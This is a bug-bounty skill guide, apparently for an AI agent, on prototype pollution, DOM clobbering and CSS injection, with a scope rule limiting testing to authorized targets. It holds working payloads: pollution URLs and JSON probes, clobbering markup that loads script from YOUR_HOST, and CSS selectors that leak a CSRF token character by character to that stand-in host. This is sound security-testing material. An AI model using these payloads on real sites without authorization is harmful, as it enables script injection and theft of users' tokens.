---
name: bugbounty-prototype-pollution
description: >
  Prototype pollution on authorized targets, client-side and server-side (Node.js). Also use for DOM clobbering and CSS injection.
---

# Bug bounty: prototype pollution and DOM tricks

## Scope rule

Test only targets the user is authorized to test. Read the program's rules first. If scope is unclear, ask
before sending traffic. Use the user's own test accounts, read the least data that proves impact, and do not
run denial-of-service or destructive tests.

## Client-side prototype pollution

**Idea.** Most JavaScript objects inherit from `Object.prototype`. If code merges user-controlled keys without filtering, the key `__proto__` writes to that shared object, and every object lacking its own copy of the property then inherits yours. (Web: PP overview)

You need three parts: a **source** that pollutes, a **gadget** (a property the code reads but never set) and a **sink** the gadget reaches. (Web: PP overview)

### Find a source

1. Try the query string and the fragment, then check `Object.prototype.foo` in the console. (Web: PP client-side)

```
/?__proto__[foo]=bar
/?__proto__.foo=bar
/#__proto__[foo]=bar
```

2. Try JSON input and web messages. `JSON.parse` creates a real `__proto__` key, which a later merge can copy. (Web: PP overview)
3. If `__proto__` is filtered, go through the constructor: `constructor[prototype][foo]=bar`. (Idea: Web: PP client-side; URL form `(general knowledge)`)
4. If the filter removes the word only once, nest it: `__pro__proto__to__[foo]=bar`. (Web: PP client-side)

Reload between attempts, because pollution lasts until the page is reloaded. `(general knowledge)`

### Find a gadget

- Pause before the target script runs, define a getter for a candidate property on `Object.prototype` that calls `console.trace()`, then continue. A trace shows where it is read; step on to see whether it reaches a sink. (Web: PP client-side)

```js
Object.defineProperty(Object.prototype, 'transport_url', {
  get() { console.trace(); return 'test'; }
})
```

- **Optional settings** are the best candidates: `config.x || defaults.x`, where nobody set `x`. If the value becomes a script `src`, pollute it with your host or a `data:` URL. (Web: PP overview)
- **`fetch()` options.** When the options object has no `headers` or `body`, polluted ones are used. This matters if the server echoes a header that the page later writes as HTML. (Web: PP browser APIs)
- **`Object.defineProperty()` as a defence.** A descriptor that omits `value` inherits a polluted `value`, so the "locked" property takes yours. (Web: PP browser APIs)
- **Libraries.** Both sources and gadgets often sit in third-party code. DOM Invader in Burp's browser searches for both. (Web: PP client-side) Record library versions and check for known issues. `(general knowledge)`

### More gadgets to test

Behaviour of the first three confirmed in Chrome 159.

- **`new Request()`** inherits a polluted `body` and `headers` exactly like `fetch()` options. With no script sink, use this to change what the victim's own request sends, for example to turn it into a CSRF. (JS Hackers pp.51-52)
- **`localStorage.name`** falls through to `Object.prototype`, but `localStorage.getItem('name')` does not. Search the scripts for the dotted form. (JS Hackers p.53)
- **`Object.defineProperty()`** also inherits `writable` and `configurable`, so a "read-only" value can be overwritten later. (JS Hackers pp.52-53)
- **Built-in methods:** `?__proto__[keys]=0` replaces a method with a string. That only breaks code, so use it to reach another branch, not as a finding. (JS Hackers p.51)

**Trace a candidate gadget.** In Burp, add `debugger;` before the page's first script. When it pauses, run this, then resume. The added `__proto__:null` keeps your own pollution from corrupting the descriptor. (JS Hackers p.54)

```js
Object.defineProperty(Object.prototype,'CANDIDATE',{__proto__:null,get(){console.trace();return 'test'}})
```

## Server-side prototype pollution

The same flaw in Node.js lasts for the life of the process and affects every user. A careless property can break the service, and you cannot undo it from outside. (Web: PP server-side) Get permission before testing production. `(general knowledge)`

- **Reflection.** Send `"__proto__":{"foo":"bar"}` in a JSON update. If the response lists `foo` as a normal property, the merge is unsafe. (Web: PP server-side)
- **Quiet probes for when nothing is reflected** (Web: PP server-side):

| Pollute | Sign of success |
|---|---|
| `"status":510` | A later error returns 510. Use an unusual code between 400 and 599 |
| `"json spaces":10` | JSON responses gain indentation. Read the raw view. Express only |
| `"content-type":"application/json; charset=utf-7"` | A UTF-7 string you send comes back decoded |

- Restore the default after each probe. (Web: PP server-side)
- Filters on `__proto__`, and Node's `--disable-proto` flag, may still leave the `constructor` route open. (Web: PP server-side)
- **Impact.** Options inherited by functions that start child processes can lead to code execution. (Web: PP server-side) Stop at the safe probe and describe that path; see the proof rules in `bugbounty-rce`. `(general knowledge)`

### With the source code, or your own copy

1. Start the app with `node --inspect app.js`, or `--inspect-brk` to pause before the first line. (JS Hackers pp.54-55)
2. Open `chrome://inspect`, attach, send your request and look at `Object.prototype` in the console.
3. Run the trace above in that console. The stack shows the file and line that read the property.
4. Use DevTools' search across all loaded files to list candidates. (JS Hackers p.55)

Do this on a local copy first: a wrong property on a live server can break it for everyone until a restart. (JS Hackers p.54)

## DOM clobbering

**Idea.** Browsers expose some elements as properties by name, so `<form name=a>` becomes `document.a`. Injected markup with no script can therefore replace values the page's code relies on. (Advanced XSS pp.40-44)

- **When to try it:** a sanitizer allows `id` and `name`, or CSP blocks script but HTML gets through. `(general knowledge)`
- **Replace a built-in.** `<form name=querySelector></form>` makes `document.querySelector` an element, so the next call fails. (Advanced XSS pp.41-43) This can stop a security script from running. `(general knowledge)`
- **Replace nested values.** A form's inputs become its properties: `<form name=body><input name=firstChild></form>` changes `document.body.firstChild`. (Advanced XSS p.44) Code that walks the DOM through such properties, as some sanitizers do, can then inspect the wrong node. `(general knowledge)`
- **Supply a missing setting.** Search for `window.X || {...}` and globals used without a check. For `config.url`, two elements with the same `id` form a collection, and a link turns into its `href` when used as a string: `(general knowledge)`

```html
<a id=config></a><a id=config name=url href="https://YOUR_HOST/x.js"></a>
```

- **Limits.** A variable declared by the page wins over a clobbered one, and you control only strings and elements, not functions. `(general knowledge)`

### Clobbering recipes

Confirmed in Chrome 159 unless marked.

| Goal | Markup | Result |
|---|---|---|
| `x` as a string (p.37) | `<a id=x href="clobbered:1">` | your `href` |
| `x.y` (p.37) | `<a id=x></a><a id=x name=y href="clobbered:1">` | your `href` |
| `x.y.z.value` (p.38) | `<form id=x name=y><input id=z value=1></form><form id=x></form>` | `1` |
| Any depth (p.39) | `<iframe name=a srcdoc="<a id=b href=clobbered:1></a>">`, plus a slow `@import` so that the frame loads first | not tested |
| Defeat an attribute filter (p.40) | `<form onclick=alert(1)><input name=attributes>` | `form.attributes.length` is `undefined`, so a removal loop never runs |
| Defeat a tag filter (p.40) | `<form><input name=nodeName>` | `nodeName` returns the input |
| Take over `getElementById('x')` (p.41) | a later `<body id=x>` | returns `BODY`, not the earlier element |
| Take over `querySelector('.x')` (p.41) | a later `<body class=x>` | returns `BODY` |

(JS Hackers, pages in the table)

- **Where to look:** `window.x || default`, sanitizers that walk `attributes`, `nodeName` or `parentNode`, and elements whose attributes hold a script or CDN host. The author used the `<body>` trick on a large site where a hidden `div` set the host for a service worker's `importScripts()`. (JS Hackers pp.36, 40-41)
- `<body>` clobbering works even when your injection lands after the element you want to replace. (JS Hackers p.41)

## CSS injection

**Where.** Input that lands in a `<style>` block, a `style` attribute, or script that sets `cssText` or `attr("style", ...)`. Custom themes and colour settings are typical. (WSTG pp.389-390)

- **Confirm** by closing the current rule and adding a visible one, such as `red} body{background:yellow`. In a `style` attribute you can only add properties, not selectors. `(general knowledge)`
- **Read attribute values.** A selector can test the start of a value and request a different URL for each match. Repeating this reveals a CSRF token one character at a time. (WSTG pp.389-390)

```css
input[name=csrf]:not([type=hidden])[value^="a"] { background: url(https://YOUR_HOST/a) }
form:has(input[name=csrf][value^="a"])          { background: url(https://YOUR_HOST/a) }
```

  Note: the guide prints the operator as `=^`; the correct form is `^=`. Hidden inputs do not load backgrounds, so style a parent with `:has()` as in the second rule.
  - The token must stay the same between steps. Either reload the frame for each character, or chain `@import` rules so that your server sends the next set. `(general knowledge)`
  - `img-src`, `font-src` and `style-src` in the CSP decide whether the request leaves. `(general knowledge)`
- **Style-only attacks remain when script is blocked.** CSP does not make injected markup harmless. (Advanced XSS p.30)
- Note: running script from CSS (`expression()`, `-o-link`, WSTG p.389) worked only in long-dead browsers.

## Proving impact

- **Pollution:** give one URL that runs `alert(document.domain)` in a clean profile, and name the source, gadget and sink. `(general knowledge)`
- **CSS:** recover a few characters of your own test account's token, then show what the token allows. `(general knowledge)`

## False positives

- `Object.prototype.foo` is set but no gadget exists. It is a real flaw, but usually low or informative. PortSwigger still advises fixing it, since a later library update may add a gadget. (Web: PP preventing)
- `?__proto__[foo]=bar` changes only the parsed parameter object, not `Object.prototype`. Check a new `{}`. `(general knowledge)`
- The property is defined on the object itself, or the object has a null prototype, so yours is never read. (Web: PP overview)

## Web sources

PortSwigger Web Security Academy, read December 2026:

- PP overview: "What is prototype pollution?" https://portswigger.net/web-security/prototype-pollution
- PP client-side: "Client-side prototype pollution vulnerabilities" https://portswigger.net/web-security/prototype-pollution/client-side
- PP browser APIs: "Prototype pollution via browser APIs" https://portswigger.net/web-security/prototype-pollution/client-side/browser-apis
- PP server-side: "Server-side prototype pollution" https://portswigger.net/web-security/prototype-pollution/server-side
- PP preventing: "Preventing prototype pollution vulnerabilities" https://portswigger.net/web-security/prototype-pollution/preventing

## Newer research

### Prototype pollution into a sandbox's configuration
- **When:** a plugin sandbox is solid, but feature flags or handlers are read from plain objects.
- **Test:** look for counters or merges keyed by user input (`t[a][b] = ...`). Try `__proto__` through the programmatic API if the UI blocks it. Then find flags or callbacks read without an own-property check.
- **Why:** a missing property falls through to `Object.prototype`.
- **Impact:** in Figma Desktop, a forged debug flag exposed an expression evaluator, a polluted `errorHandler` gave XSS, and an unrestricted file-write IPC call gave code execution. The victim had to run the plugin. Fixed within hours. (CTBB: Figma RCE)

## Research sources

- Figma RCE: "Zero-Click RCE in Figma Desktop: A Race-Conditioned Prototype Pollution Chain That Escapes the Plugin Sandbox", Benjamin Mamoud (DavenSec). https://lab.ctbb.show/research/figma-desktop-zero-click-rce/

Products named are examples, not targets. Fix status is as each article gave it.

## Citations

Page numbers are PDF pages. Lines marked `Note:` or `(general knowledge)` do not come from a source.
Payloads were not run against a live app, so verify them.

- WSTG = OWASP Web Security Testing Guide 4.2 (CC BY-SA)
- Advanced XSS (Golubovic)
- JS Hackers = JavaScript for Hackers (Gareth Heyes, 2022)

## Related skills

`bugbounty-xss`, `bugbounty-xss-bypass`, `bugbounty-csrf`, `bugbounty-clickjacking`, `bugbounty-cors`, `bugbounty-postmessage`, `bugbounty-open-redirect`, `bugbounty-cspt`, `bugbounty-client-side-sweep`
